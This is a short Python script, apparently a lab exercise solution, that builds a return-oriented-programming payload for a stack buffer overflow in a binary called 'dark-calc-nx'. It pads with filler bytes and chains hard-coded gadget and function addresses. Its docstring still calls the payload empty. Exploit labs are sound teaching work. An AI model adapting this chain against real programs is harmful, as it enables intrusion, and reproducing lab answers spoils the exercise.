#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys, struct

def p64(x): return struct.pack("<Q", x)

chain  = p64(0x401a33)   
chain += p64(4)          
chain += p64(0x401978)   
chain += p64(0x4016e0)   
chain += p64(0)

payload = b"A" * 16 + b"B" * 8 + chain
sys.stdout.buffer.write(payload + b"\n")